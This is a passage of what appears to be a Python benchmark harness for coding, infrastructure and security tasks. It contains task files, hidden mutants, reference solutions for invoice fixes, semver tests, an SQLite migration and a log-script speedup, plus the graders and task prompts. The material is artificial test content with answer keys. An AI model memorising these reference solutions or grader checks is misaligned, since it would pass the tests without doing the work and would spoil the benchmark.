""", "models.py": '''from dataclasses import dataclass
from decimal import Decimal


@dataclass
class Customer:
    name: str
    country: str


class Invoice:
    def __init__(self, customer, lines=[]):
        self.customer = customer
        self.lines = lines

    def add(self, description, unit_price, quantity=1):
        self.lines.append((description, Decimal(str(unit_price)), quantity))
        return self
''', "tax.py": '''from decimal import Decimal

RATES = {"NL": Decimal("0.21"), "BE": Decimal("0.21"), "DE": Decimal("0.19"), "LU": Decimal("0.17")}


def vat_rate(country):
    return RATES[country]
''', "invoice.py": '''from decimal import Decimal

from tax import vat_rate

SHIPPING = Decimal("4.95")
FREE_SHIPPING_FROM = Decimal("50.00")


def subtotal(invoice):
    return sum((price * qty for _, price, qty in invoice.lines), Decimal(0))


def total(invoice, discount_pct=0):
    sub = subtotal(invoice)
    if sub < FREE_SHIPPING_FROM:
        sub += SHIPPING
    sub -= sub * Decimal(discount_pct) / 100
    with_vat = sub * (1 + vat_rate(invoice.customer.country))
    return with_vat.quantize(Decimal("0.01"))
''', "test_invoice.py": '''import unittest
from decimal import Decimal

from invoice import total
from models import Customer, Invoice


class TotalTest(unittest.TestCase):
    def test_free_shipping(self):
        inv = Invoice(Customer("Acme", "NL"), [])
        inv.add("disk", "60.00")
        self.assertEqual(total(inv), Decimal("72.60"))

    def test_lower_case_country(self):
        inv = Invoice(Customer("Bakker", "nl"), [])
        inv.add("cable", "10.00", 2)
        self.assertEqual(total(inv), Decimal("30.19"))


if __name__ == "__main__":
    unittest.main()
'''}
BILL_REF = {"models.py": BILL["models.py"].replace("lines=[]):", "lines=None):").replace("self.lines = lines", "self.lines = list(lines or [])"),
            "tax.py": BILL["tax.py"].replace("return RATES[country]", "return RATES[country.upper()]"),
            "invoice.py": BILL["invoice.py"].replace("from decimal import Decimal\n", "from decimal import ROUND_HALF_UP, Decimal\n").replace('''    sub = subtotal(invoice)
    if sub < FREE_SHIPPING_FROM:
        sub += SHIPPING
    sub -= sub * Decimal(discount_pct) / 100
''', '''    sub = subtotal(invoice)
    sub -= sub * Decimal(discount_pct) / 100
    if sub < FREE_SHIPPING_FROM:
        sub += SHIPPING
''').replace('quantize(Decimal("0.01"))', 'quantize(Decimal("0.01"), rounding=ROUND_HALF_UP)')}
def bill_expected(lines, country, pct):
    D = decimal.Decimal; sub = sum((D(str(p)) * q for p, q in lines), D(0)); sub -= sub * D(pct) / 100
    if sub < D("50.00"): sub += D("4.95")
    rate = {"NL": D("0.21"), "BE": D("0.21"), "DE": D("0.19"), "LU": D("0.17")}[country.upper()]
    return (sub * (1 + rate)).quantize(D("0.01"), rounding=decimal.ROUND_HALF_UP)
BILL_CASES = [([("60.00", 1)], "NL", 0), ([("10.00", 2)], "nl", 0), ([("52.00", 1)], "DE", 10), ([("48.00", 1)], "be", 0), ([("45.00", 1)], "NL", 10),
              ([("9.99", 3), ("0.35", 7)], "Lu", 5), ([("12.50", 1)], "LU", 0), ([("0.05", 1)], "NL", 50), ([("50.50", 1)], "NL", 0), ([("51.50", 1)], "de", 0)]  # the last two end on half a cent
def check_billing(d):
    r = subprocess.run([sys.executable, "-m", "unittest", "-q", "test_invoice"], cwd=d, capture_output=True, text=True, timeout=60); need(r.returncode == 0, "test_invoice.py fails: " + r.stderr[-200:])
    need((d / "test_invoice.py").read_text() == BILL["test_invoice.py"], "test_invoice.py was changed")
    code = f'''import json, sys
sys.path.insert(0, ".")
from invoice import total
from models import Customer, Invoice
out = []
for lines, country, pct in {BILL_CASES!r}:
    inv = Invoice(Customer("x", country))
    for p, q in lines: inv.add("item", p, q)
    out.append(str(total(inv, pct)))
a, b = Invoice(Customer("a", "NL")), Invoice(Customer("b", "NL")); a.add("x", "1.00")
print(json.dumps({{"totals": out, "shared": len(b.lines)}}))
'''
    r = subprocess.run([sys.executable, "-c", code], cwd=d, capture_output=True, text=True, timeout=60); need(r.returncode == 0, "running the package fails: " + r.stderr[-200:])
    o = json.loads(r.stdout.strip().splitlines()[-1]); need(o["shared"] == 0, "invoices share their lines")
    for (lines, country, pct), got in zip(BILL_CASES, o["totals"]): need(got == str(bill_expected(lines, country, pct)), f"total({lines}, {country}, {pct}%) = {got}, README says {bill_expected(lines, country, pct)}")

# --- coding: write tests good enough to catch broken versions of a module
SEMVER = '''"""Semantic versions, a subset of semver.org 2.0.0.

parse(text) -> Version: "MAJOR.MINOR.PATCH", optionally "-PRERELEASE" and/or "+BUILD". Numbers have no leading zeros
    (0 itself is fine), pre-release identifiers are dot-separated [0-9A-Za-z-]+ (numeric ones without leading zeros),
    build metadata is dropped. Anything else raises ValueError.
compare(a, b) -> -1, 0 or 1 for version strings. MAJOR, MINOR, PATCH compare numerically. A pre-release sorts before
    its release. Pre-releases compare identifier by identifier: numeric ones numerically and below alphanumeric ones,
    alphanumeric ones in ASCII order, and if all shared ones are equal the longer list is higher. Build metadata is ignored.
bump(version, part) -> str: part is "major", "minor" or "patch"; lower fields reset to 0 and any pre-release is dropped.
    A pre-release bumps to its own release first: bump("1.2.3-rc.1", "patch") == "1.2.3",
    bump("1.3.0-rc.1", "minor") == "1.3.0", bump("2.0.0-rc.1", "major") == "2.0.0".
satisfies(version, rng) -> bool, rng being one of:
    "^X.Y.Z"  same MAJOR and at least X.Y.Z; for 0.Y.Z the same MINOR too, for 0.0.Z exactly that version
    "~X.Y.Z"  same MAJOR.MINOR and at least X.Y.Z
    "X.Y.Z"   exactly that version
    comparators separated by spaces, all of which must hold: ">=1.2.0 <2.0.0" (operators >=, >, <=, <, =)
    A pre-release version satisfies a range only if it is "X.Y.Z" exactly or a comparator names a pre-release of the
    same MAJOR.MINOR.PATCH.
"""
import re
from typing import NamedTuple

_NUM = r"0|[1-9]\\d*"
_ID = r"(?:0|[1-9]\\d*|\\d*[A-Za-z-][0-9A-Za-z-]*)"
_RE = re.compile(rf"^({_NUM})\\.({_NUM})\\.({_NUM})(?:-({_ID}(?:\\.{_ID})*))?(?:\\+[0-9A-Za-z-]+(?:\\.[0-9A-Za-z-]+)*)?$")


class Version(NamedTuple):
    major: int
    minor: int
    patch: int
    pre: tuple = ()


def parse(text):
    m = _RE.fullmatch(text) if isinstance(text, str) else None
    if not m:
        raise ValueError(f"not a version: {text!r}")
    pre = tuple(int(x) if x.isdigit() else x for x in m.group(4).split(".")) if m.group(4) else ()
    return Version(int(m.group(1)), int(m.group(2)), int(m.group(3)), pre)


def _pre_key(pre):
    return [(0, x, "") if isinstance(x, int) else (1, 0, x) for x in pre]


def _cmp(a, b):
    if a[:3] != b[:3]:
        return -1 if a[:3] < b[:3] else 1
    if a.pre == b.pre:
        return 0
    if not a.pre or not b.pre:
        return 1 if not a.pre else -1
    ka, kb = _pre_key(a.pre), _pre_key(b.pre)
    return -1 if ka < kb else 1


def compare(a, b):
    return _cmp(parse(a), parse(b))


def bump(version, part):
    v = parse(version)
    if part == "major":
        new = (v.major, 0, 0) if v.pre and v.minor == v.patch == 0 else (v.major + 1, 0, 0)
    elif part == "minor":
        new = (v.major, v.minor, 0) if v.pre and v.patch == 0 else (v.major, v.minor + 1, 0)
    elif part == "patch":
        new = (v.major, v.minor, v.patch) if v.pre else (v.major, v.minor, v.patch + 1)
    else:
        raise ValueError(f"unknown part: {part!r}")
    return "%d.%d.%d" % new


def _ops(rng):
    r = rng.strip()
    if r[:1] in "^~":
        v = parse(r[1:])
        if r[0] == "~":
            upper = Version(v.major, v.minor + 1, 0, (0,))
        elif v.major:
            upper = Version(v.major + 1, 0, 0, (0,))
        elif v.minor:
            upper = Version(0, v.minor + 1, 0, (0,))
        else:
            upper = Version(0, 0, v.patch + 1, (0,))
        return [(">=", v), ("<", upper)]
    out = []
    for part in r.split():
        m = re.match(r"^(>=|<=|>|<|=)?(.+)$", part)
        out.append((m.group(1) or "=", parse(m.group(2))))
    return out


def satisfies(version, rng):
    v, ops = parse(version), _ops(rng)
    test = {">=": lambda c: c >= 0, ">": lambda c: c > 0, "<=": lambda c: c <= 0, "<": lambda c: c < 0, "=": lambda c: c == 0}
    if not all(test[op](_cmp(v, other)) for op, other in ops):
        return False
    if v.pre:
        return any(other.pre and other[:3] == v[:3] for _, other in ops)
    return True
'''
MUTANTS = {  # name: (text in SEMVER, replacement); each breaks one rule of the docstring
    "string-compare": ("if a[:3] != b[:3]:\n        return -1 if a[:3] < b[:3] else 1", "if a[:3] != b[:3]:\n        return -1 if tuple(map(str, a[:3])) < tuple(map(str, b[:3])) else 1"),
    "pre-after-release": ("return 1 if not a.pre else -1", "return -1 if not a.pre else 1"),
    "pre-ids-as-text": ('return [(0, x, "") if isinstance(x, int) else (1, 0, x) for x in pre]', "return [str(x) for x in pre]"),
    "shorter-pre-wins": ("return -1 if ka < kb else 1", "return -1 if (ka < kb) != (ka[:len(kb)] == kb or kb[:len(ka)] == ka) else 1"),
    "caret-zero-major": ("elif v.minor:\n            upper = Version(0, v.minor + 1, 0, (0,))", "elif v.minor:\n            upper = Version(1, 0, 0, (0,))"),
    "caret-zero-zero": ("upper = Version(0, 0, v.patch + 1, (0,))", "upper = Version(0, 1, 0, (0,))"),
    "tilde-next-minor": ("upper = Version(v.major, v.minor + 1, 0, (0,))", "upper = Version(v.major + 1, 0, 0, (0,))"),
    "patch-of-pre": ("new = (v.major, v.minor, v.patch) if v.pre else (v.major, v.minor, v.patch + 1)", "new = (v.major, v.minor, v.patch + 1)"),
    "minor-keeps-patch": ("else (v.major, v.minor + 1, 0)", "else (v.major, v.minor + 1, v.patch)"),
    "build-not-ignored": ("return _cmp(parse(a), parse(b))", "return 0 if a == b else (_cmp(parse(a), parse(b)) or (-1 if a < b else 1))"),
    "leading-zeros": ('_NUM = r"0|[1-9]\\d*"', '_NUM = r"\\d+"'),
    "lt-inclusive": ('"<": lambda c: c < 0', '"<": lambda c: c <= 0'),
    "pre-in-any-range": ("return any(other.pre and other[:3] == v[:3] for _, other in ops)", "return True"),
}
SEMVER_TESTS_REF = '''import unittest

from semver import bump, compare, parse, satisfies


class ParseTest(unittest.TestCase):
    def test_valid(self):
        self.assertEqual(parse("1.2.3"), (1, 2, 3, ()))
        self.assertEqual(parse("1.2.3-rc.1+build.5"), (1, 2, 3, ("rc", 1)))
        self.assertEqual(parse("0.0.0-0"), (0, 0, 0, (0,)))

    def test_invalid(self):
        for bad in ["1.2", "1.2.3.4", "01.2.3", "1.02.3", "1.2.03", "1.2.3-01", "1.2.3-", "v1.2.3", "1.2.3+", "", "1.2.3\\n", " 1.2.3", None, 123]:
            with self.assertRaises(ValueError, msg=bad):
                parse(bad)


class CompareTest(unittest.TestCase):
    def test_order(self):
        chain = ["1.0.0-alpha", "1.0.0-alpha.1", "1.0.0-alpha.beta", "1.0.0-beta", "1.0.0-beta.2", "1.0.0-beta.11", "1.0.0-rc.1", "1.0.0", "1.9.0", "1.10.0", "2.0.0"]
        for a, b in zip(chain, chain[1:]):
            self.assertEqual(compare(a, b), -1, (a, b))
            self.assertEqual(compare(b, a), 1, (b, a))

    def test_equal(self):
        self.assertEqual(compare("1.0.0+a", "1.0.0+b"), 0)
        self.assertEqual(compare("1.0.0-rc.1+x", "1.0.0-rc.1"), 0)


class BumpTest(unittest.TestCase):
    def test_bump(self):
        cases = [("1.2.3", "patch", "1.2.4"), ("1.2.3", "minor", "1.3.0"), ("1.2.3", "major", "2.0.0"), ("1.2.3-rc.1", "patch", "1.2.3"),
                 ("1.3.0-rc.1", "minor", "1.3.0"), ("2.0.0-rc.1", "major", "2.0.0"), ("1.2.3-rc.1", "minor", "1.3.0"), ("1.2.3-rc.1", "major", "2.0.0"),
                 ("1.2.3+b", "patch", "1.2.4")]
        for v, part, want in cases:
            self.assertEqual(bump(v, part), want, (v, part))


class SatisfiesTest(unittest.TestCase):
    def test_ranges(self):
        yes = [("1.2.3", "^1.2.3"), ("1.9.9", "^1.2.3"), ("0.2.9", "^0.2.3"), ("0.0.3", "^0.0.3"), ("1.2.9", "~1.2.3"), ("1.5.0", ">=1.2.0 <2.0.0"),
               ("1.2.0", ">=1.2.0 <2.0.0"), ("2.0.0", "2.0.0"), ("1.0.0-rc.2", ">=1.0.0-rc.1"), ("1.0.0-rc.1", "1.0.0-rc.1"), ("1.2.4", ">1.2.3"), ("1.2.3", "<=1.2.3")]
        no = [("2.0.0", "^1.2.3"), ("1.2.2", "^1.2.3"), ("0.3.0", "^0.2.3"), ("0.0.4", "^0.0.3"), ("0.1.0", "^0.0.3"), ("1.3.0", "~1.2.3"), ("2.0.0", ">=1.2.0 <2.0.0"),
              ("1.5.0-rc.1", ">=1.2.0 <2.0.0"), ("1.3.0-rc.1", "^1.2.3"), ("1.2.3", ">1.2.3"), ("1.2.3", "<1.2.3"), ("1.0.0-rc.2", ">=0.9.0-rc.1")]
        for v, r in yes:
            self.assertTrue(satisfies(v, r), (v, r))
        for v, r in no:
            self.assertFalse(satisfies(v, r), (v, r))


if __name__ == "__main__":
    unittest.main()
'''
def semver_same():
    """Behaves exactly like SEMVER, but the text differs: tests that compare source code fail on it."""
    return SEMVER.replace("import re\n", "import re  # same module, other text\n").replace("ka, kb = _pre_key(a.pre), _pre_key(b.pre)\n    return -1 if ka < kb else 1",
                                                                              "left, right = _pre_key(a.pre), _pre_key(b.pre)\n    return -1 if left < right else 1")
def semver_variant(name):
    if name is None: return SEMVER
    old, new = MUTANTS[name]; assert SEMVER.count(old) == 1, name; return SEMVER.replace(old, new)
def run_tests(tests, module):
    w = pathlib.Path(tempfile.mkdtemp(prefix="semver-"))
    try:
        for p in tests: shutil.copy(p, w / p.name)
        (w / "semver.py").write_text(module)
        r = subprocess.run([sys.executable, "-m", "unittest", "discover", "-s", str(w), "-p", "test*.py"], cwd=w, capture_output=True, text=True, timeout=60)
        return r.returncode == 0 and re.search(r"Ran [1-9]", r.stderr), r.stderr[-300:]
    except subprocess.TimeoutExpired: return False, "timeout"
    finally: shutil.rmtree(w, ignore_errors=True)
def check_semver(d):
    need((d / "semver.py").read_text() == SEMVER, "semver.py was changed")
    tests = sorted(d.glob("test*.py")); need(tests, "no test*.py files")
    ok, why = run_tests(tests, SEMVER); need(ok, "the tests fail on the correct semver.py: " + why)
    ok, why = run_tests(tests, semver_same()); need(ok, "the tests fail on a copy of semver.py that behaves the same: test behaviour, not source text. " + why)
    survived = [n for n in MUTANTS if run_tests(tests, semver_variant(n))[0]]
    need(len(survived) <= 1, f"{len(survived)} of {len(MUTANTS)} broken versions pass your tests: {', '.join(survived)}")

# --- coding/infra: SQLite schema migration with dirty data
def shop_rows():
    r = random.Random(5); first = ["anna", "bob", "chris", "dana", "erik", "fatima", "gert", "hana", "ivo", "joost", "kim", "lars", "mila", "noor", "omar"]
    users = []
    for i in range(1, 51):
        n = f"{first[i % len(first)]}{i}"; users.append((i, n.title(), f"{n}@{r.choice(['example.com', 'mail.test', 'corp.example'])}"))
    users[8] = (9, "Chris9", " Chris9@Mail.TEST ")  # the lowest id of a duplicate pair is the messy one
    users += [(51, "Anna K", " " + users[6][2].upper() + " "), (52, "Bob Dup", users[11][2].upper()), (53, "Mila", users[29][2].title()), (54, "chris9", "chris9@mail.test")]
    emails = [u[2] for u in users]; orders = []
    def vary(e): e = e.strip(); return r.choice([e, e.upper(), e.title(), " " + e, e + " "])
    for i in range(1, 401):
        roll = r.random(); e = None if i in (77, 301) else (f"ghost{i}@nowhere.test" if roll < 0.02 else vary(r.choice(emails)))
        orders.append((i, e, r.randint(100, 250000), f"2025-{r.randint(1, 12):02d}-{r.randint(1, 28):02d}"))
    return users, orders
def shop_db(path):
    users, orders = shop_rows(); db = sqlite3.connect(path)
    db.executescript("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, email TEXT);\nCREATE TABLE orders(id INTEGER PRIMARY KEY, user_email TEXT, amount_cents INTEGER, created TEXT);\nPRAGMA user_version = 1;")
    db.executemany("INSERT INTO users VALUES(?,?,?)", users); db.executemany("INSERT INTO orders VALUES(?,?,?,?)", orders); db.commit(); db.close()
def shop_expected():
    users, orders = shop_rows(); keep = {}
    for i, n, e in sorted(users): keep.setdefault(e.strip().lower(), (i, n))
    u = sorted((i, n, e) for e, (i, n) in keep.items())
    o = sorted((i, keep[e.strip().lower()][0], a, c) for i, e, a, c in orders if e and e.strip().lower() in keep)
    orphans = sorted((i, e, a, c) for i, e, a, c in orders if not (e and e.strip().lower() in keep))
    return u, o, orphans
MIGRATE_REF = '''import sqlite3, sys

db = sqlite3.connect(sys.argv[1], isolation_level=None)
if db.execute("PRAGMA user_version").fetchone()[0] >= 2:
    sys.exit(0)
try:
    db.executescript("""
        BEGIN IMMEDIATE;
        CREATE TEMP TABLE keep AS SELECT lower(trim(email)) AS e, min(id) AS id FROM users GROUP BY lower(trim(email));
        CREATE TABLE users_new(id INTEGER PRIMARY KEY, name TEXT, email TEXT NOT NULL UNIQUE);
        INSERT INTO users_new SELECT u.id, u.name, k.e FROM users u JOIN keep k ON k.id = u.id;
        CREATE TABLE orphan_orders(id INTEGER PRIMARY KEY, user_email TEXT, amount_cents INTEGER, created TEXT);
        INSERT INTO orphan_orders SELECT id, user_email, amount_cents, created FROM orders
            WHERE user_email IS NULL OR lower(trim(user_email)) NOT IN (SELECT e FROM keep);
        CREATE TABLE orders_new(id INTEGER PRIMARY KEY, user_id INTEGER NOT NULL REFERENCES users(id), amount_cents INTEGER, created TEXT);
        INSERT INTO orders_new SELECT o.id, k.id, o.amount_cents, o.created FROM orders o JOIN keep k ON k.e = lower(trim(o.user_email));
        DROP TABLE orders; DROP TABLE users;
        ALTER TABLE users_new RENAME TO users; ALTER TABLE orders_new RENAME TO orders;
        CREATE INDEX orders_user_id ON orders(user_id);
        DROP TABLE keep;
        PRAGMA user_version = 2;
        COMMIT;
    """)
except Exception:
    if db.in_transaction:
        db.execute("ROLLBACK")
    raise
'''
def check_migrate(d):
    need((d / "migrate.py").exists(), "no migrate.py"); w = d / "chk-migrate"; w.mkdir(exist_ok=True); p = w / "app.db"
    if p.exists(): p.unlink()
    shop_db(p); dumps = []
    for _ in range(2):
        r = subprocess.run([sys.executable, str(d / "migrate.py"), str(p)], cwd=w, capture_output=True, text=True, timeout=60); need(r.returncode == 0, "migrate.py failed: " + r.stderr[-200:])
        db = sqlite3.connect(p); dumps.append("\n".join(db.iterdump())); db.close()
    need(dumps[0] == dumps[1], "a second run changed the database"); db = sqlite3.connect(p)
    need(db.execute("PRAGMA user_version").fetchone()[0] == 2, "user_version is not 2")
    cols = lambda t: {c[1]: c for c in db.execute(f"PRAGMA table_info({t})")}
    uc, oc = cols("users"), cols("orders")
    need(set(uc) == {"id", "name", "email"} and uc["email"][3] == 1, "users must have id, name, email NOT NULL"); need(set(oc) == {"id", "user_id", "amount_cents", "created"} and oc["user_id"][3] == 1, "orders must have id, user_id NOT NULL, amount_cents, created")
    uniq = [ix for ix in db.execute("PRAGMA index_list(users)") if ix[2] and [c[2] for c in db.execute(f"PRAGMA index_info('{ix[1]}')")] == ["email"]]; need(uniq, "users.email is not UNIQUE")
    need([(f[2], f[3], f[4] or "id") for f in db.execute("PRAGMA foreign_key_list(orders)")] == [("users", "user_id", "id")], "orders.user_id must reference users(id)")  # no column = the primary key
    need(any([c[2] for c in db.execute(f"PRAGMA index_info('{ix[1]}')")][:1] == ["user_id"] for ix in db.execute("PRAGMA index_list(orders)")), "no index on orders.user_id")
    need(not db.execute("PRAGMA foreign_key_check").fetchall(), "foreign key violations")
    u, o, orphans = shop_expected()
    need(db.execute("SELECT id, name, email FROM users ORDER BY id").fetchall() == u, "users are wrong (merge duplicates into the lowest id, emails trimmed and lower-case)")
    need(db.execute("SELECT id, user_id, amount_cents, created FROM orders ORDER BY id").fetchall() == o, "orders are wrong")
    need(db.execute("SELECT id, user_email, amount_cents, created FROM orphan_orders ORDER BY id").fetchall() == orphans, "orphan_orders is wrong")
    db.close()

# --- network: subnet plan
VLANS = [(10, "servers", 400), (20, "office", 254), (30, "wifi", 1000), (40, "voip", 120), (50, "printers", 30), (60, "cameras", 62),
         (70, "mgmt", 14), (80, "guests", 500), (90, "lab", 2), (100, "dmz", 6), (110, "storage", 400), (120, "backup", 126), (130, "iot", 100), (140, "video", 12)]
BLOCK, RESERVED = ipaddress.ip_network("10.40.0.0/20"), ipaddress.ip_network("10.40.4.0/24")
def plan():
    out, used = {}, [RESERVED]; skipped = []
    for vid, _, hosts in sorted(VLANS, key=lambda v: (-v[2], v[0])):
        p = 32
        while 2 ** (32 - p) - 2 < hosts + 1: p -= 1
        net = next((n for n in BLOCK.subnets(new_prefix=p) if not any(n.overlaps(u) for u in used)), None)
        if net is None: skipped.append(vid); continue
        used.append(net); out[str(vid)] = {"subnet": str(net), "gateway": str(net.network_address + 1), "broadcast": str(net.broadcast_address)}
    out["unallocated"] = skipped; return out
def check_plan(d):
    a, want = json.loads((d / "plan.json").read_text()), plan()
    need(sorted(map(str, a.get("unallocated") or [])) == sorted(map(str, want["unallocated"])), f"unallocated: {a.get('unallocated')!r}")
    for vid, _, hosts in VLANS:
        if vid in want["unallocated"]: need(str(vid) not in a, f"VLAN {vid} does not fit but got a subnet"); continue
        need(a.get(str(vid)) == want[str(vid)], f"VLAN {vid}: {a.get(str(vid))!r}")

# --- coding: make a slow script fast, with exactly the same output
LOGSTATS = '''"""Summary of a request log: one request per line, "TIMESTAMP IP METHOD PATH STATUS MILLISECONDS". Other lines are skipped."""
import sys


def main(path):
    rows = []
    for line in open(path):
        parts = line.split()
        if len(parts) != 6 or not parts[4].isdigit() or not parts[5].isdigit():
            continue
        rows.append(parts)
    print(f"requests {len(rows)}")
    ips = []
    for r in rows:
        if r[1] not in ips:
            ips.append(r[1])
    counts = [(ip, sum(1 for r in rows if r[1] == ip)) for ip in ips]
    counts.sort(key=lambda c: (-c[1], c[0]))
    print(f"unique_ips {len(ips)}")
    for ip, n in counts[:10]:
        print(f"top {ip} {n}")
    paths = []
    for r in rows:
        if r[3] not in paths:
            paths.append(r[3])
    for p in sorted(paths):
        ms = sorted(int(r[5]) for r in rows if r[3] == p)
        errors = len([r for r in rows if r[3] == p and int(r[4]) >= 500])
        p95 = ms[min(len(ms) - 1, (len(ms) * 95 + 99) // 100 - 1)]
        print(f"path {p} {len(ms)} p95={p95}ms errors={100 * errors / len(ms):.1f}%")


if __name__ == "__main__":
    main(sys.argv[1])
'''
LOGSTATS_REF = '''"""Summary of a request log: one request per line, "TIMESTAMP IP METHOD PATH STATUS MILLISECONDS". Other lines are skipped."""
import sys
from collections import Counter, defaultdict


def main(path):
    ips, ms, errors, n = Counter(), defaultdict(list), Counter(), 0
    with open(path) as f:
        for line in f:
            parts = line.split()
            if len(parts) != 6 or not parts[4].isdigit() or not parts[5].isdigit():
                continue
            n += 1
            ips[parts[1]] += 1
            ms[parts[3]].append(int(parts[5]))
            if int(parts[4]) >= 500:
                errors[parts[3]] += 1
    out = [f"requests {n}", f"unique_ips {len(ips)}"]
    out += [f"top {ip} {c}" for ip, c in sorted(ips.items(), key=lambda c: (-c[1], c[0]))[:10]]
    for p in sorted(ms):
        v = sorted(ms[p])
        p95 = v[min(len(v) - 1, (len(v) * 95 + 99) // 100 - 1)]
        out.append(f"path {p} {len(v)} p95={p95}ms errors={100 * errors[p] / len(v):.1f}%")
    print("\\n".join(out))


if __name__ == "__main__":
    main(sys.argv[1])
'''
def request_log(path, n, seed):
    r = random.Random(seed); paths = ["/", "/login", "/api/items", "/api/items/42", "/api/search", "/static/app.js", "/health", "/admin", "/api/orders", "/export.csv"]
    ips = [f"10.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}" for _ in range(max(3, n // 15))]
    with open(path, "w") as f:
        for i in range(n):
            if i % 997 == 13: f.write("# rotated\n" if i % 2 else "garbage line\n"); continue
            f.write(f"2025-12-0{1 + i % 9}T10:{i % 60:02d}:{i % 59:02d}Z {r.choice(ips[:20]) if r.random() < 0.3 else r.choice(ips)} {r.choice(['GET', 'POST'])} {r.choice(paths)} "
                    f"{r.choice([200] * 30 + [301, 404, 500, 502, 503])} {int(r.expovariate(1 / 80)) + 1}\n")
def run_stats(script, log):
    t0 = time.monotonic(); r = subprocess.run([sys.executable, str(script), str(log)], capture_output=True, text=True, timeout=60); return r, time.monotonic() - t0
def check_logstats(d):
    w = d / "chk-logs"; w.mkdir(exist_ok=True); slow = w / "original.py"; slow.write_text(LOGSTATS); fast = w / "reference.py"; fast.write_text(LOGSTATS_REF)
    small = [w / "tiny.log", w / "small.log"]; (w / "tiny.log").write_text("x\n2025 1.1.1.1 GET / 200 5\n2025 1.1.1.2 GET / 503 7\n2025 1.1.1.2 GET /a 200 x\n\n2025 1.1.1.1 GET /b 500 9\n")
    request_log(small[1], 3000, 1)
    for log in small:
        want, got = run_stats(slow, log)[0].stdout, run_stats(d / "logstats.py", log)[0]
        need(got.returncode == 0, f"logstats.py fails on {log.name}: {got.stderr[-200:]}"); need(got.stdout == want, f"output differs from the original on {log.name}")
    big = w / "big.log"; request_log(big, 300000, 2)
    want, got = run_stats(fast, big)[0].stdout, None
    try: got, secs = run_stats(d / "logstats.py", big)
    except subprocess.TimeoutExpired: need(False, "takes over 60 s on 300,000 lines")
    need(got.returncode == 0 and got.stdout == want, "wrong output on the 300,000-line log")
    need(secs < 5, f"took {secs:.1f} s on 300,000 lines, must be under 5 s")
    import ast
    mods = set()
    for n in ast.walk(ast.parse((d / "logstats.py").read_text())):
        if isinstance(n, ast.Import): mods |= {a.name.split(".")[0] for a in n.names}
        elif isinstance(n, ast.ImportFrom) and n.level == 0: mods.add((n.module or "").split(".")[0])
    need(not mods - set(sys.stdlib_module_names) - {"__future__"}, f"not standard library: {sorted(mods - set(sys.stdlib_module_names) - {'__future__'})}")

def _tls_task():
    files, info = tls()
    return files, {"fullchain.pem": info["good"] + info["inter"], "privkey.pem": info["goodkey"], "answer.json": json.dumps({"expires": tls_expiry(), "serial": info["serial"]})}
def _lazy(task, fn):
    """TLS files are made with openssl on first use, not at import."""
    class Files(dict):
        def items(self): self.update(fn()[0]); return dict.items(self)
    class Ref(dict):
        def items(self): self.update(fn()[1]); return dict.items(self)
        def __bool__(self): return True
    task["files"], task["ref"] = Files(), Ref(); return task

TASKS = {
 "sshd-hardening": dict(kind="security", check=check_sshd, files={"sshd_config": SSHD_START}, ref={"sshd_config": SSHD_REF},
   prompt="sshd_config is for a server reachable from the internet. Harden it, keeping port 22 and PAM:\n"
          "- Only alice, bob, sftpuser and root may log in.\n- root only from 10.0.0.5, and only with a key.\n"
          "- Password and keyboard-interactive logins only from the office network 10.0.0.0/24; from anywhere else keys only.\n"
          "- sftpuser may only use SFTP, locked into /srv/sftp, with no forwarding or tunnels of any kind. Everyone else keeps a normal shell.\n"
          "- No X11 or agent forwarding for anyone, and at most 3 authentication attempts per connection.\n"
          "Check your work with sshd's own tools (sshd -t, sshd -T -C ...), passing a throwaway host key with -h. Do not touch /etc/ssh."),
 "systemd-sandbox": dict(kind="sysadmin", check=check_unit, files={"report-web.service": UNIT_START}, ref={"report-web.service": UNIT_REF},
   prompt="report-web.service runs as root without any sandboxing. Make it run as user and group reportweb and harden it until "
          "`systemd-analyze security --offline=yes report-web.service` rates its exposure 2.0 or lower. It must keep working: bind TCP port 443, "
          "make outgoing IPv4 and IPv6 connections and DNS lookups through systemd-resolved, read /etc/report-web, write /var/lib/report-web and "
          "/var/log/report-web, and run its Python program. Do not change ExecStart. Do not install the unit; systemd-analyze verify must pass."),
 "tls-chain": _lazy(dict(kind="infra", check=check_tls,
   prompt="We need to serve https://www.example.test with nginx from the files in this folder: certificates and private keys in no particular order. "
          "Clients trust only root.pem. Write fullchain.pem (the server certificate first, then the intermediate certificate(s) it needs, without the root) "
          "and privkey.pem (its private key). Pick a certificate that is valid today, is for www.example.test, chains to root.pem and whose key you have. "
          "Also write answer.json with \"expires\" (that certificate's notAfter date as YYYY-MM-DD) and \"serial\" (its serial number in hex, no colons)."), _tls_task),
 "incident-timeline": dict(kind="security", check=check_incident, files=INCIDENT_FILES, ref={"answer.json": json.dumps(INCIDENT)},
   prompt="web1 was compromised. You have its nginx access.log, the reports app's app.log, sshd's auth.log and the deploy user's deploy.bash_history (all times UTC). "
          "Work out what happened and write answer.json with: entry_ip (the address that broke in through the web app), first_exploit (the time of its first "
          "successful exploit request, as YYYY-MM-DDTHH:MM:SSZ), stolen_file (the file it stole that let it log in), login_ip and user (the SSH login that followed), "
          "and persistence (a list of the absolute paths of every file the attacker created or changed to keep access)."),
 "backdoor-review": dict(kind="security", check=check_tokens, files={}, init=tok_init, ref=TOK_REF,
   prompt="This git repository holds a small token service. The last commit is a refactor by a new contributor. Review that commit for security problems. "
          "Undo only what is harmful and keep the refactor itself (tokens.py, logconf.py and the JSON logging, including which user a log line is about). "
          "Write REVIEW.md listing each problem with its file and what it allows. Do not rewrite git history; a new commit is fine. test_app.py must pass."),
 "billing-bugs": dict(kind="coding", check=check_billing, files=BILL, ref=BILL_REF,
   prompt="test_invoice.py fails. Fix the cause without changing the test. README.md describes how invoice totals must be calculated: make the code follow it in every case, not just the tested ones."),
 "write-tests": dict(kind="coding", check=check_semver, files={"semver.py": SEMVER}, ref={"test_semver.py": SEMVER_TESTS_REF},
   prompt="semver.py is correct and its docstring is the specification. Write test_semver.py (unittest) that passes on it and fails on versions of "
          "semver.py that break any rule in the docstring: your tests will be run against hidden broken copies. Do not change semver.py."),
 "sqlite-migration": dict(kind="coding", check=check_migrate, files={}, init=lambda d: shop_db(d / "app.db"), ref={"migrate.py": MIGRATE_REF},
   prompt="app.db is our app's SQLite database at schema version 1 (PRAGMA user_version). Write migrate.py so `python3 migrate.py PATH` upgrades it to version 2:\n"
          "- users(id, name, email): email trimmed and lower-case, NOT NULL and UNIQUE. Users whose emails are then equal are merged into the one with the lowest id, keeping its name.\n"
